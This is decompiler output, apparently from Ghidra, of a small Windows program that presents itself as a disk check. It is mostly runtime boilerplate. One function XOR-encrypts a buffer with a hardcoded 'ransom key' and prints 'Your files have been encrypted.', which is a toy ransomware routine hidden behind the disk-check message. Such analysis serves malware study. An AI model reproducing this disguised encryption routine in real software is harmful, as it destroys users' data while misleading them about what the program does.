typedef unsigned char   undefined;

typedef unsigned char    bool;
typedef unsigned char    byte;
typedef unsigned int    dword;
typedef pointer32 ImageBaseOffset32;

typedef long long    longlong;
typedef unsigned long long    qword;
typedef unsigned char    uchar;
typedef unsigned int    uint;
typedef unsigned long    ulong;
typedef unsigned long long    ulonglong;
typedef unsigned char    undefined1;
typedef unsigned short    undefined2;
typedef unsigned int    undefined4;
typedef unsigned long long    undefined8;
typedef unsigned short    ushort;
typedef short    wchar_t;
typedef unsigned short    word;
typedef unsigned short    wchar16;
typedef struct _RTL_CRITICAL_SECTION _RTL_CRITICAL_SECTION, *P_RTL_CRITICAL_SECTION;

typedef struct _RTL_CRITICAL_SECTION *PRTL_CRITICAL_SECTION;

typedef PRTL_CRITICAL_SECTION LPCRITICAL_SECTION;

typedef struct _RTL_CRITICAL_SECTION_DEBUG _RTL_CRITICAL_SECTION_DEBUG, *P_RTL_CRITICAL_SECTION_DEBUG;

typedef struct _RTL_CRITICAL_SECTION_DEBUG *PRTL_CRITICAL_SECTION_DEBUG;

typedef long LONG;

typedef void *HANDLE;

typedef ulonglong ULONG_PTR;

typedef ushort WORD;

typedef struct _LIST_ENTRY _LIST_ENTRY, *P_LIST_ENTRY;

typedef struct _LIST_ENTRY LIST_ENTRY;

typedef ulong DWORD;

struct _RTL_CRITICAL_SECTION {
    PRTL_CRITICAL_SECTION_DEBUG DebugInfo;
    LONG LockCount;
    LONG RecursionCount;
    HANDLE OwningThread;
    HANDLE LockSemaphore;
    ULONG_PTR SpinCount;
};

struct _RTL_CRITICAL_SECTION_DEBUG {
    WORD Type;
    WORD CreatorBackTraceIndex;
    struct _RTL_CRITICAL_SECTION *CriticalSection;
    LIST_ENTRY ProcessLocksList;
    DWORD EntryCount;
    DWORD ContentionCount;
    DWORD Flags;
    WORD CreatorBackTraceIndexHigh;
    WORD SpareWORD;
};

struct _LIST_ENTRY {
    struct _LIST_ENTRY *Flink;
    struct _LIST_ENTRY *Blink;
};

typedef struct _EXCEPTION_POINTERS _EXCEPTION_POINTERS, *P_EXCEPTION_POINTERS;

typedef LONG (*PTOP_LEVEL_EXCEPTION_FILTER)(struct _EXCEPTION_POINTERS *);

typedef struct _EXCEPTION_RECORD _EXCEPTION_RECORD, *P_EXCEPTION_RECORD;

typedef struct _EXCEPTION_RECORD EXCEPTION_RECORD;

typedef EXCEPTION_RECORD *PEXCEPTION_RECORD;

typedef struct _CONTEXT _CONTEXT, *P_CONTEXT;

typedef struct _CONTEXT *PCONTEXT;

typedef void *PVOID;

typedef ulonglong DWORD64;

typedef union _union_54 _union_54, *P_union_54;

typedef struct _M128A _M128A, *P_M128A;

typedef struct _M128A M128A;

typedef struct _XSAVE_FORMAT _XSAVE_FORMAT, *P_XSAVE_FORMAT;

typedef struct _XSAVE_FORMAT XSAVE_FORMAT;

typedef XSAVE_FORMAT XMM_SAVE_AREA32;

typedef struct _struct_55 _struct_55, *P_struct_55;

typedef ulonglong ULONGLONG;

typedef longlong LONGLONG;

typedef uchar BYTE;

struct _EXCEPTION_POINTERS {
    PEXCEPTION_RECORD ExceptionRecord;
    PCONTEXT ContextRecord;
};

struct _EXCEPTION_RECORD {
    DWORD ExceptionCode;
    DWORD ExceptionFlags;
    struct _EXCEPTION_RECORD *ExceptionRecord;
    PVOID ExceptionAddress;
    DWORD NumberParameters;
    ULONG_PTR ExceptionInformation[15];
};

struct _struct_55 {
    M128A Header[2];
    M128A Legacy[8];
    M128A Xmm0;
    M128A Xmm1;
    M128A Xmm2;
    M128A Xmm3;
    M128A Xmm4;
    M128A Xmm5;
    M128A Xmm6;
    M128A Xmm7;
    M128A Xmm8;
    M128A Xmm9;
    M128A Xmm10;
    M128A Xmm11;
    M128A Xmm12;
    M128A Xmm13;
    M128A Xmm14;
    M128A Xmm15;
};

struct _M128A {
    ULONGLONG Low;
    LONGLONG High;
};

struct _XSAVE_FORMAT {
    WORD ControlWord;
    WORD StatusWord;
    BYTE TagWord;
    BYTE Reserved1;
    WORD ErrorOpcode;
    DWORD ErrorOffset;
    WORD ErrorSelector;
    WORD Reserved2;
    DWORD DataOffset;
    WORD DataSelector;
    WORD Reserved3;
    DWORD MxCsr;
    DWORD MxCsr_Mask;
    M128A FloatRegisters[8];
    M128A XmmRegisters[16];
    BYTE Reserved4[96];
};

union _union_54 {
    XMM_SAVE_AREA32 FltSave;
    struct _struct_55 s;
};

struct _CONTEXT {
    DWORD64 P1Home;
    DWORD64 P2Home;
    DWORD64 P3Home;
    DWORD64 P4Home;
    DWORD64 P5Home;
    DWORD64 P6Home;
    DWORD ContextFlags;
    DWORD MxCsr;
    WORD SegCs;
    WORD SegDs;
    WORD SegEs;
    WORD SegFs;
    WORD SegGs;
    WORD SegSs;
    DWORD EFlags;
    DWORD64 Dr0;
    DWORD64 Dr1;
    DWORD64 Dr2;
    DWORD64 Dr3;
    DWORD64 Dr6;
    DWORD64 Dr7;
    DWORD64 Rax;
    DWORD64 Rcx;
    DWORD64 Rdx;
    DWORD64 Rbx;
    DWORD64 Rsp;
    DWORD64 Rbp;
    DWORD64 Rsi;
    DWORD64 Rdi;
    DWORD64 R8;
    DWORD64 R9;
    DWORD64 R10;
    DWORD64 R11;
    DWORD64 R12;
    DWORD64 R13;
    DWORD64 R14;
    DWORD64 R15;
    DWORD64 Rip;
    union _union_54 u;
    M128A VectorRegister[26];
    DWORD64 VectorControl;
    DWORD64 DebugControl;
    DWORD64 LastBranchToRip;
    DWORD64 LastBranchFromRip;
    DWORD64 LastExceptionToRip;
    DWORD64 LastExceptionFromRip;
};

typedef PTOP_LEVEL_EXCEPTION_FILTER LPTOP_LEVEL_EXCEPTION_FILTER;

typedef struct _iobuf _iobuf, *P_iobuf;

struct _iobuf {
    char *_ptr;
    int _cnt;
    char *_base;
    int _flag;
    int _file;
    int _charbuf;
    int _bufsiz;
    char *_tmpfname;
};

typedef struct _iobuf FILE;

typedef char *va_list;

typedef struct lconv lconv, *Plconv;

struct lconv {
    char *decimal_point;
    char *thousands_sep;
    char *grouping;
    char *int_curr_symbol;
    char *currency_symbol;
    char *mon_decimal_point;
    char *mon_thousands_sep;
    char *mon_grouping;
    char *positive_sign;
    char *negative_sign;
    char int_frac_digits;
    char frac_digits;
    char p_cs_precedes;
    char p_sep_by_space;
    char n_cs_precedes;
    char n_sep_by_space;
    char p_sign_posn;
    char n_sign_posn;
    wchar_t *_W_decimal_point;
    wchar_t *_W_thousands_sep;
    wchar_t *_W_int_curr_symbol;
    wchar_t *_W_currency_symbol;
    wchar_t *_W_mon_decimal_point;
    wchar_t *_W_mon_thousands_sep;
    wchar_t *_W_positive_sign;
    wchar_t *_W_negative_sign;
};

typedef ulonglong size_t;

typedef struct _MEMORY_BASIC_INFORMATION _MEMORY_BASIC_INFORMATION, *P_MEMORY_BASIC_INFORMATION;

typedef ULONG_PTR SIZE_T;

struct _MEMORY_BASIC_INFORMATION {
    PVOID BaseAddress;
    PVOID AllocationBase;
    DWORD AllocationProtect;
    SIZE_T RegionSize;
    DWORD State;
    DWORD Protect;
    DWORD Type;
};

typedef char CHAR;

typedef wchar_t WCHAR;

typedef WCHAR *LPWSTR;

typedef WCHAR *LPCWSTR;

typedef CHAR *LPCSTR;

typedef struct _MEMORY_BASIC_INFORMATION *PMEMORY_BASIC_INFORMATION;

typedef CHAR *LPSTR;

typedef struct IMAGE_DOS_HEADER IMAGE_DOS_HEADER, *PIMAGE_DOS_HEADER;

struct IMAGE_DOS_HEADER {
    char e_magic[2]; // Magic number
    word e_cblp; // Bytes of last page
    word e_cp; // Pages in file
    word e_crlc; // Relocations
    word e_cparhdr; // Size of header in paragraphs
    word e_minalloc; // Minimum extra paragraphs needed
    word e_maxalloc; // Maximum extra paragraphs needed
    word e_ss; // Initial (relative) SS value
    word e_sp; // Initial SP value
    word e_csum; // Checksum
    word e_ip; // Initial IP value
    word e_cs; // Initial (relative) CS value
    word e_lfarlc; // File address of relocation table
    word e_ovno; // Overlay number
    word e_res[4][4]; // Reserved words
    word e_oemid; // OEM identifier (for e_oeminfo)
    word e_oeminfo; // OEM information; e_oemid specific
    word e_res2[10][10]; // Reserved words
    dword e_lfanew; // File address of new exe header
    byte e_program[64]; // Actual DOS program
};

typedef DWORD *PDWORD;

typedef int BOOL;

typedef BOOL *LPBOOL;

typedef void *LPCVOID;

typedef void *LPVOID;

typedef uint UINT;

typedef struct _IMAGE_RUNTIME_FUNCTION_ENTRY _IMAGE_RUNTIME_FUNCTION_ENTRY, *P_IMAGE_RUNTIME_FUNCTION_ENTRY;

struct _IMAGE_RUNTIME_FUNCTION_ENTRY {
    ImageBaseOffset32 BeginAddress;
    dword EndAddress; // Apply ImageBaseOffset32 to see reference
    ImageBaseOffset32 UnwindInfoAddressOrData;
};

typedef struct IMAGE_FILE_HEADER IMAGE_FILE_HEADER, *PIMAGE_FILE_HEADER;

struct IMAGE_FILE_HEADER {
    word Machine; // 34404
    word NumberOfSections;
    dword TimeDateStamp;
    dword PointerToSymbolTable;
    dword NumberOfSymbols;
    word SizeOfOptionalHeader;
    word Characteristics;
};

typedef struct IMAGE_OPTIONAL_HEADER64 IMAGE_OPTIONAL_HEADER64, *PIMAGE_OPTIONAL_HEADER64;

typedef struct IMAGE_DATA_DIRECTORY IMAGE_DATA_DIRECTORY, *PIMAGE_DATA_DIRECTORY;

struct IMAGE_OPTIONAL_HEADER64 {
    word Magic;
    byte MajorLinkerVersion;
    byte MinorLinkerVersion;
    dword SizeOfCode;
    dword SizeOfInitializedData;
    dword SizeOfUninitializedData;
    ImageBaseOffset32 AddressOfEntryPoint;
    ImageBaseOffset32 BaseOfCode;
    pointer64 ImageBase;
    dword SectionAlignment;
    dword FileAlignment;
    word MajorOperatingSystemVersion;
    word MinorOperatingSystemVersion;
    word MajorImageVersion;
    word MinorImageVersion;
    word MajorSubsystemVersion;
    word MinorSubsystemVersion;
    dword Win32VersionValue;
    dword SizeOfImage;
    dword SizeOfHeaders;
    dword CheckSum;
    word Subsystem;
    word DllCharacteristics;
    qword SizeOfStackReserve;
    qword SizeOfStackCommit;
    qword SizeOfHeapReserve;
    qword SizeOfHeapCommit;
    dword LoaderFlags;
    dword NumberOfRvaAndSizes;
    struct IMAGE_DATA_DIRECTORY DataDirectory[16];
};

struct IMAGE_DATA_DIRECTORY {
    ImageBaseOffset32 VirtualAddress;
    dword Size;
};

typedef struct IMAGE_SECTION_HEADER IMAGE_SECTION_HEADER, *PIMAGE_SECTION_HEADER;

typedef union Misc Misc, *PMisc;

typedef enum SectionFlags {
    IMAGE_SCN_TYPE_NO_PAD=8,
    IMAGE_SCN_RESERVED_0001=16,
    IMAGE_SCN_CNT_CODE=32,
    IMAGE_SCN_CNT_INITIALIZED_DATA=64,
    IMAGE_SCN_CNT_UNINITIALIZED_DATA=128,
    IMAGE_SCN_LNK_OTHER=256,
    IMAGE_SCN_LNK_INFO=512,
    IMAGE_SCN_RESERVED_0040=1024,
    IMAGE_SCN_LNK_REMOVE=2048,
    IMAGE_SCN_LNK_COMDAT=4096,
    IMAGE_SCN_GPREL=32768,
    IMAGE_SCN_MEM_16BIT=131072,
    IMAGE_SCN_MEM_PURGEABLE=131072,
    IMAGE_SCN_MEM_LOCKED=262144,
    IMAGE_SCN_MEM_PRELOAD=524288,
    IMAGE_SCN_ALIGN_1BYTES=1048576,
    IMAGE_SCN_ALIGN_2BYTES=2097152,
    IMAGE_SCN_ALIGN_4BYTES=3145728,
    IMAGE_SCN_ALIGN_8BYTES=4194304,
    IMAGE_SCN_ALIGN_16BYTES=5242880,
    IMAGE_SCN_ALIGN_32BYTES=6291456,
    IMAGE_SCN_ALIGN_64BYTES=7340032,
    IMAGE_SCN_ALIGN_128BYTES=8388608,
    IMAGE_SCN_ALIGN_256BYTES=9437184,
    IMAGE_SCN_ALIGN_512BYTES=10485760,
    IMAGE_SCN_ALIGN_1024BYTES=11534336,
    IMAGE_SCN_ALIGN_2048BYTES=12582912,
    IMAGE_SCN_ALIGN_4096BYTES=13631488,
    IMAGE_SCN_ALIGN_8192BYTES=14680064,
    IMAGE_SCN_LNK_NRELOC_OVFL=16777216,
    IMAGE_SCN_MEM_DISCARDABLE=33554432,
    IMAGE_SCN_MEM_NOT_CACHED=67108864,
    IMAGE_SCN_MEM_NOT_PAGED=134217728,
    IMAGE_SCN_MEM_SHARED=268435456,
    IMAGE_SCN_MEM_EXECUTE=536870912,
    IMAGE_SCN_MEM_READ=1073741824,
    IMAGE_SCN_MEM_WRITE=2147483648
} SectionFlags;

union Misc {
    dword PhysicalAddress;
    dword VirtualSize;
};

struct IMAGE_SECTION_HEADER {
    char Name[8];
    union Misc Misc;
    ImageBaseOffset32 VirtualAddress;
    dword SizeOfRawData;
    dword PointerToRawData;
    dword PointerToRelocations;
    dword PointerToLinenumbers;
    word NumberOfRelocations;
    word NumberOfLinenumbers;
    enum SectionFlags Characteristics;
};

typedef struct IMAGE_NT_HEADERS64 IMAGE_NT_HEADERS64, *PIMAGE_NT_HEADERS64;

struct IMAGE_FILE_HEADER {
    word Machine; // 34404
    word NumberOfSections;
    dword TimeDateStamp;
    dword PointerToSymbolTable;
    dword NumberOfSymbols;
    word SizeOfOptionalHeader;
    word Characteristics;
};

struct IMAGE_OPTIONAL_HEADER64 {
    word Magic;
    byte MajorLinkerVersion;
    byte MinorLinkerVersion;
    dword SizeOfCode;
    dword SizeOfInitializedData;
    dword SizeOfUninitializedData;
    ImageBaseOffset32 AddressOfEntryPoint;
    ImageBaseOffset32 BaseOfCode;
    pointer64 ImageBase;
    dword SectionAlignment;
    dword FileAlignment;
    word MajorOperatingSystemVersion;
    word MinorOperatingSystemVersion;
    word MajorImageVersion;
    word MinorImageVersion;
    word MajorSubsystemVersion;
    word MinorSubsystemVersion;
    dword Win32VersionValue;
    dword SizeOfImage;
    dword SizeOfHeaders;
    dword CheckSum;
    word Subsystem;
    word DllCharacteristics;
    qword SizeOfStackReserve;
    qword SizeOfStackCommit;
    qword SizeOfHeapReserve;
    qword SizeOfHeapCommit;
    dword LoaderFlags;
    dword NumberOfRvaAndSizes;
    struct IMAGE_DATA_DIRECTORY DataDirectory[16];
};

struct IMAGE_NT_HEADERS64 {
    char Signature[4];
    struct IMAGE_FILE_HEADER FileHeader;
    struct IMAGE_OPTIONAL_HEADER64 OptionalHeader;
};

typedef struct IMAGE_BASE_RELOCATION IMAGE_BASE_RELOCATION, *PIMAGE_BASE_RELOCATION;

struct IMAGE_BASE_RELOCATION {
    dword VirtualAddress;
    dword SizeOfBlock;
};

typedef struct IMAGE_THUNK_DATA64 IMAGE_THUNK_DATA64, *PIMAGE_THUNK_DATA64;

struct IMAGE_THUNK_DATA64 {
    qword StartAddressOfRawData;
    qword EndAddressOfRawData;
    qword AddressOfIndex;
    qword AddressOfCallBacks;
    dword SizeOfZeroFill;
    dword Characteristics;
};

typedef int (*_onexit_t)(void);



undefined4 DAT_14000c080;
int DAT_140008050;
undefined FUN_140001770;
undefined4 DAT_14000c00c;
undefined4 DAT_14000c078;
undefined4 DAT_14000c074;
undefined4 DAT_14000c070;
int DAT_14000c090;
undefined4 DAT_14000c0c0;
undefined DAT_14000c004;
undefined4 DAT_14000c060;
undefined4 DAT_14000c050;
undefined8 DAT_14000c018;
undefined8 DAT_14000c020;
undefined4 DAT_14000c028;
undefined FUN_140001000;
longlong DAT_14000c040;
int DAT_14000c048;
int DAT_14000c008;
LPTOP_LEVEL_EXCEPTION_FILTER DAT_14000c0d0;
undefined *PTR___initenv_14000d258;
uint DAT_14000c028;
undefined8 *DAT_14000c020;
undefined FUN_140001e10;
int DAT_14000c00c;
uint DAT_14000c010;
undefined4 DAT_14000c090;
undefined FUN_140001470;
undefined *PTR_FUN_1400080d0;
undefined *PTR_s_ransom_key_0123456789abcdef_140008010;
undefined *PTR_s_Your_files_have_been_encrypted._S_140008000;
undefined DAT_140009066;
undefined *PTR_DAT_140008020;
undefined8 DAT_140007bf0;
undefined UNK_140007be8;
undefined FUN_1400015a0;
int DAT_14000c030;
int DAT_140008040;
uint DAT_14000c0a4;
longlong DAT_14000c0a8;
int DAT_14000c0a0;
undefined4 DAT_14000c0a4;
undefined1 *DAT_14000c0a8;
undefined8 DAT_14000c0b0;
undefined *DAT_14000c0d0;
DWORD *DAT_14000c0e0;
undefined DAT_14000c100;
int DAT_14000c0e8;
undefined4 *DAT_14000c0e0;
int *DAT_14000c0e0;
void *DAT_14000c0e0;
IMAGE_SECTION_HEADER IMAGE_SECTION_HEADER_140000188;
undefined DAT_140000318;
IMAGE_DOS_HEADER IMAGE_DOS_HEADER_140000000;
dword DWORD_14000d000;
undefined DAT_140008060;
undefined8 DAT_140009620;
int DAT_14000caf0;
undefined FUN_140006790;
undefined DAT_14000cb00;
undefined DAT_14000cb28;
undefined *PTR_DAT_140008080;
undefined DAT_14000caa0;
undefined8 *DAT_14000caa8;
undefined8 *DAT_14000c180;
undefined DAT_140009600;
undefined *PTR__fmode_14000d298;
undefined *PTR__commode_14000d288;
undefined8 DAT_14000cb60;
undefined DAT_14000cb78;
undefined DAT_14000cb74;
undefined DAT_14000cb70;

void FUN_140001000(void)

{
  return;
}



// WARNING: Removing unreachable block (ram,0x000140001118)
// WARNING: Removing unreachable block (ram,0x000140001122)

undefined8 FUN_140001010(void)

{
  undefined4 *puVar1;
  
  DAT_14000c078 = 1;
  DAT_14000c074 = 1;
  DAT_14000c070 = 1;
  DAT_14000c00c = 0;
  if (DAT_14000c090 == 0) {
    __set_app_type(1);
  }
  else {
    __set_app_type(2);
  }
  puVar1 = (undefined4 *)FUN_1400073e0();
  *puVar1 = DAT_14000c0c0;
  puVar1 = (undefined4 *)FUN_1400073f0();
  *puVar1 = DAT_14000c080;
  FUN_140001690();
  if (DAT_140008050 == 1) {
    FUN_140001e00(FUN_140001770);
    return 0;
  }
  return 0;
}



// WARNING: Globals starting with '_' overlap smaller symbols at the same address

void FUN_140001140(void)

{
  _DAT_14000c004 = DAT_14000c060;
  __getmainargs(&DAT_14000c028,&DAT_14000c020,&DAT_14000c018,DAT_14000c050,&DAT_14000c004);
  return;
}



ulonglong FUN_140001190(undefined *param_1,undefined *param_2,ulonglong param_3,ulonglong param_4)

{
  int iVar1;
  undefined8 *puVar2;
  bool bVar3;
  uint uVar4;
  longlong lVar5;
  undefined8 *puVar6;
  size_t sVar7;
  void *_Dst;
  ulonglong uVar8;
  undefined8 uVar9;
  undefined8 uVar10;
  longlong lVar11;
  size_t _Size;
  undefined8 *puVar12;
  longlong unaff_GS_OFFSET;
  
  lVar11 = *(longlong *)(*(longlong *)(unaff_GS_OFFSET + 0x30) + 8);
  while( true ) {
    lVar5 = 0;
    LOCK();
    if (DAT_14000c040 == 0) {
      DAT_14000c040 = lVar11;
    }
    else {
      lVar5 = DAT_14000c040;
    }
    UNLOCK();
    if (lVar5 == 0) break;
    if (lVar11 == lVar5) {
      bVar3 = true;
joined_r0x0001400011ec:
      if (DAT_14000c048 == 1) {
        _amsg_exit(0x1f);
      }
      else if (DAT_14000c048 == 0) {
        DAT_14000c048 = 1;
        _initterm();
      }
      else {
        DAT_14000c008 = 1;
      }
      if (DAT_14000c048 == 1) {
        _initterm();
        DAT_14000c048 = 2;
      }
      if (!bVar3) {
        LOCK();
        DAT_14000c040 = 0;
        UNLOCK();
      }
      uVar8 = 0;
      uVar10 = 2;
      uVar9 = 0;
      tls_callback_0(0,2);
      FUN_140001a60(uVar9,uVar10,uVar8,param_4);
      DAT_14000c0d0 = SetUnhandledExceptionFilter(FUN_140001e10);
      FUN_1400074f0(FUN_140001000);
      FUN_140001870();
      uVar4 = DAT_14000c028;
      iVar1 = DAT_14000c028 + 1;
      _Size = (longlong)iVar1 * 8;
      puVar6 = malloc(_Size);
      puVar12 = DAT_14000c020;
      if ((int)uVar4 < 1) {
        puVar12 = puVar6;
      }
      else {
        lVar11 = 0;
        do {
          sVar7 = strlen(*(char **)((longlong)puVar12 + lVar11));
          _Dst = malloc(sVar7 + 1);
          *(void **)((longlong)puVar6 + lVar11) = _Dst;
          puVar2 = (undefined8 *)((longlong)puVar12 + lVar11);
          lVar11 = lVar11 + 8;
          memcpy(_Dst,(void *)*puVar2,sVar7 + 1);
        } while (_Size - 8 != lVar11);
        puVar12 = puVar6 + (longlong)iVar1 + -1;
      }
      *puVar12 = 0;
      DAT_14000c020 = puVar6;
      FUN_140001670();
      uVar9 = DAT_14000c018;
      uVar8 = (ulonglong)DAT_14000c028;
      *(undefined8 *)__initenv_exref = DAT_14000c018;
      uVar8 = FUN_140001570(uVar8,(ulonglong)DAT_14000c020,uVar9,param_4);
      DAT_14000c010 = (uint)uVar8;
      if (DAT_14000c00c == 0) {
                    // WARNING: Subroutine does not return
        exit(DAT_14000c010);
      }
      if (DAT_14000c008 == 0) {
        _cexit();
        return (ulonglong)DAT_14000c010;
      }
      return uVar8;
    }
    Sleep(1000);
  }
  bVar3 = false;
  goto joined_r0x0001400011ec;
}



void entry(undefined *param_1,undefined *param_2,ulonglong param_3,ulonglong param_4)

{
  DAT_14000c090 = 0;
  FUN_140001190(param_1,param_2,param_3,param_4);
  return;
}



int FUN_140001440(_onexit_t param_1)

{
  _onexit_t p_Var1;
  
  p_Var1 = _onexit(param_1);
  return -(uint)(p_Var1 == (_onexit_t)0x0);
}



void FUN_140001460(void)

{
  FUN_140001440(FUN_140001470);
  return;
}



void FUN_140001470(void)

{
  return;
}



int FUN_140001480(byte *param_1,ulonglong param_2,undefined8 param_3,undefined8 param_4)

{
  int iVar1;
  FILE *pFVar2;
  ulonglong local_res10;
  undefined8 local_res18;
  undefined8 local_res20;
  
  local_res10 = param_2;
  local_res18 = param_3;
  local_res20 = param_4;
  pFVar2 = (FILE *)(*(code *)PTR_FUN_1400080d0)(1);
  iVar1 = FUN_1400026b0(pFVar2,param_1,&local_res10);
  return iVar1;
}



void FUN_1400014d4(longlong param_1,ulonglong param_2,ulonglong param_3,undefined8 param_4)

{
  size_t sVar1;
  ulonglong local_10;
  
  sVar1 = strlen(PTR_s_ransom_key_0123456789abcdef_140008010);
  for (local_10 = 0; local_10 < param_2; local_10 = local_10 + 1) {
    param_3 = (ulonglong)*(byte *)(local_10 + param_1);
    *(byte *)(local_10 + param_1) =
         *(byte *)(local_10 + param_1) ^
         PTR_s_ransom_key_0123456789abcdef_140008010[local_10 % sVar1];
  }
  FUN_140001480(&DAT_140009066,(ulonglong)PTR_s_Your_files_have_been_encrypted__S_140008000,param_3,
                param_4);
  return;
}



undefined8 FUN_140001570(undefined8 param_1,ulonglong param_2,undefined8 param_3,undefined8 param_4)

{
  FUN_140001670();
  FUN_140001480((byte *)"Disk check finished. Nothing to do.\n",param_2,param_3,param_4);
  return 0;
}



void FUN_1400015a0(void)

{
  code *pcVar1;
  
  pcVar1 = *(code **)PTR_DAT_140008020;
  while (pcVar1 != (code *)0x0) {
    (*pcVar1)();
    pcVar1 = *(code **)(PTR_DAT_140008020 + 8);
    PTR_DAT_140008020 = PTR_DAT_140008020 + 8;
  }
  return;
}



void FUN_1400015f0(void)

{
  int iVar1;
  ulonglong uVar2;
  ulonglong uVar3;
  undefined8 *puVar4;
  
  uVar2 = 0;
  do {
    uVar3 = uVar2;
    iVar1 = (int)uVar3;
    uVar2 = (ulonglong)(iVar1 + 1);
  } while ((&DAT_140007bf0)[iVar1 + 1] != 0);
  if (iVar1 != 0) {
    puVar4 = &DAT_140007bf0 + uVar3;
    do {
      (*(code *)*puVar4)();
      puVar4 = puVar4 + -1;
    } while (puVar4 != (undefined8 *)(&UNK_140007be8 + (uVar3 - (iVar1 - 1)) * 8));
  }
  FUN_140001440(FUN_1400015a0);
  return;
}



void FUN_140001670(void)

{
  if (DAT_14000c030 == 0) {
    DAT_14000c030 = 1;
    FUN_1400015f0();
    return;
  }
  return;
}



undefined8 FUN_140001690(void)

{
  return 0;
}



undefined8 tls_callback_1(undefined8 param_1,uint param_2)

{
  if ((param_2 == 3) || (param_2 == 0)) {
    FUN_140002170(param_1,param_2);
    return 1;
  }
  return 1;
}



// WARNING: Removing unreachable block (ram,0x00014000171b)
// WARNING: Removing unreachable block (ram,0x000140001720)
// WARNING: Removing unreachable block (ram,0x000140001728)
// WARNING: Removing unreachable block (ram,0x00014000172a)
// WARNING: Removing unreachable block (ram,0x000140001733)

undefined8 tls_callback_0(undefined8 param_1,int param_2)

{
  if (DAT_140008040 != 2) {
    DAT_140008040 = 2;
  }
  if ((param_2 == 2) || (param_2 != 1)) {
    return 1;
  }
  FUN_140002170(param_1,1);
  return 1;
}



undefined8 FUN_140001760(void)

{
  return 0;
}



undefined8 FUN_140001770(undefined4 *param_1)

{
  double param6;
  double param5;
  double param4;
  char *param3;
  FILE *param0;
  char *param2;
  
  switch(*param_1) {
  default:
    param2 = "Unknown error";
    break;
  case 1:
    param2 = "Argument domain error (DOMAIN)";
    break;
  case 2:
    param2 = "Argument singularity (SIGN)";
    break;
  case 3:
    param2 = "Overflow range error (OVERFLOW)";
    break;
  case 4:
    param2 = "The result is too small to be represented (UNDERFLOW)";
    break;
  case 5:
    param2 = "Total loss of significance (TLOSS)";
    break;
  case 6:
    param2 = "Partial loss of significance (PLOSS)";
  }
  param6 = *(double *)(param_1 + 8);
  param5 = *(double *)(param_1 + 6);
  param4 = *(double *)(param_1 + 4);
  param3 = *(char **)(param_1 + 2);
  param0 = FUN_140007500(2);
  fprintf(param0,"_matherr(): %s in %s(%g, %g)  (retval=%g)\n",param2,param3,param4,param5,param6);
  return 0;
}



void FUN_140001870(void)

{
  return;
}



void FUN_140001880(char *param_1,undefined8 param_2,undefined8 param_3,undefined8 param_4)

{
  FILE *pFVar1;
  undefined8 local_res10;
  undefined8 local_res18;
  undefined8 local_res20;
  
  local_res10 = param_2;
  local_res18 = param_3;
  local_res20 = param_4;
  pFVar1 = FUN_140007500(2);
  fwrite("Mingw-w64 runtime failure:\n",1,0x1b,pFVar1);
  pFVar1 = FUN_140007500(2);
  vfprintf(pFVar1,param_1,(va_list)&local_res10);
                    // WARNING: Subroutine does not return
  abort();
}



void FUN_1400018f0(ulonglong param_1,undefined8 param_2,ulonglong param_3,ulonglong param_4)

{
  BOOL BVar1;
  DWORD DVar2;
  ulonglong *puVar3;
  IMAGE_SECTION_HEADER *pIVar4;
  undefined4 *puVar5;
  IMAGE_DOS_HEADER *pIVar6;
  SIZE_T SVar7;
  PDWORD lpflOldProtect;
  longlong lVar8;
  undefined8 uVar9;
  uint uVar10;
  _MEMORY_BASIC_INFORMATION local_58;
  
  lVar8 = (longlong)(int)DAT_14000c0a4;
  if ((int)DAT_14000c0a4 < 1) {
    lVar8 = 0;
  }
  else {
    param_4 = 0;
    puVar3 = (ulonglong *)(DAT_14000c0a8 + 0x18);
    do {
      param_3 = *puVar3;
      if ((param_3 <= param_1) && (param_3 = param_3 + *(uint *)(puVar3[1] + 8), param_1 < param_3))
      {
        return;
      }
      uVar10 = (int)param_4 + 1;
      param_4 = (ulonglong)uVar10;
      puVar3 = puVar3 + 5;
    } while (uVar10 != DAT_14000c0a4);
  }
  pIVar4 = FUN_1400023a0(param_1);
  if (pIVar4 == (IMAGE_SECTION_HEADER *)0x0) {
                    // WARNING: Subroutine does not return
    FUN_140001880("Address %p has no image-section",param_1,param_3,param_4);
  }
  lVar8 = lVar8 * 0x28;
  puVar5 = (undefined4 *)(DAT_14000c0a8 + lVar8);
  *(IMAGE_SECTION_HEADER **)(puVar5 + 8) = pIVar4;
  *puVar5 = 0;
  pIVar6 = FUN_1400024e0();
  uVar10 = pIVar4->VirtualAddress;
  *(char **)(DAT_14000c0a8 + 0x18 + lVar8) = pIVar6->e_magic + uVar10;
  SVar7 = VirtualQuery(pIVar6->e_magic + uVar10,&local_58,0x30);
  if (SVar7 == 0) {
                    // WARNING: Subroutine does not return
    FUN_140001880("  VirtualQuery failed for %d bytes at address %p",
                  (ulonglong)(pIVar4->Misc).PhysicalAddress,
                  *(undefined8 *)(DAT_14000c0a8 + 0x18 + lVar8),param_4);
  }
  if (((local_58.Protect - 4 & 0xfffffffb) != 0) && ((local_58.Protect - 0x40 & 0xffffffbf) != 0)) {
    uVar9 = 0x40;
    if (local_58.Protect == 2) {
      uVar9 = 4;
    }
    lpflOldProtect = (PDWORD)(lVar8 + DAT_14000c0a8);
    *(PVOID *)(lpflOldProtect + 2) = local_58.BaseAddress;
    *(SIZE_T *)(lpflOldProtect + 4) = local_58.RegionSize;
    BVar1 = VirtualProtect(local_58.BaseAddress,local_58.RegionSize,(DWORD)uVar9,lpflOldProtect);
    if (BVar1 == 0) {
      DVar2 = GetLastError();
                    // WARNING: Subroutine does not return
      FUN_140001880("  VirtualProtect failed with code 0x%x",(ulonglong)DVar2,uVar9,lpflOldProtect);
    }
  }
  DAT_14000c0a4 = DAT_14000c0a4 + 1;
  return;
}



// WARNING: Removing unreachable block (ram,0x000140001af1)
// WARNING: Removing unreachable block (ram,0x000140001c00)
// WARNING: Removing unreachable block (ram,0x000140001c08)
// WARNING: Removing unreachable block (ram,0x000140001c16)
// WARNING: Removing unreachable block (ram,0x000140001afd)
// WARNING: Removing unreachable block (ram,0x000140001b07)
// WARNING: Removing unreachable block (ram,0x000140001b0a)
// WARNING: Removing unreachable block (ram,0x000140001b12)
// WARNING: Removing unreachable block (ram,0x000140001db0)
// WARNING: Removing unreachable block (ram,0x000140001b1e)
// WARNING: Removing unreachable block (ram,0x000140001b2b)
// WARNING: Removing unreachable block (ram,0x000140001b9f)
// WARNING: Removing unreachable block (ram,0x000140001bbc)
// WARNING: Removing unreachable block (ram,0x000140001bbe)
// WARNING: Removing unreachable block (ram,0x000140001bc7)
// WARNING: Removing unreachable block (ram,0x000140001d20)
// WARNING: Removing unreachable block (ram,0x000140001bde)
